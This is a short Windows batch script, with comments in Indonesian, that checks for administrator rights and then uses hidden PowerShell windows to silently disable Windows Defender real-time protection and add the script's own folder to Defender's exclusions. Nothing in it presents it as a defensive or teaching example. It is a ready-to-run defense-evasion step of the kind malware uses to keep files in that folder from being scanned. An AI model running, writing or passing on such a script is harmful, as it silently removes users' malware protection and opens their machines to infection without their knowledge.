@echo off
:: ===============================
:: Nonaktifkan Realtime Protection Windows Defender Sementara (Silent)
:: Tambahkan folder current ke exclusion
:: ===============================

:: Cek hak Administrator
net session >nul 2>&1
if %errorLevel% neq 0 (
    exit /b
)

:: Nonaktifkan Real-time Protection secara silent
powershell -WindowStyle Hidden -Command "Set-MpPreference -DisableRealtimeMonitoring $true"

:: Tambahkan folder current ke exclusion
set "currentFolder=%~dp0"
powershell -WindowStyle Hidden -Command "Add-MpPreference -ExclusionPath '%currentFolder%'"

exit
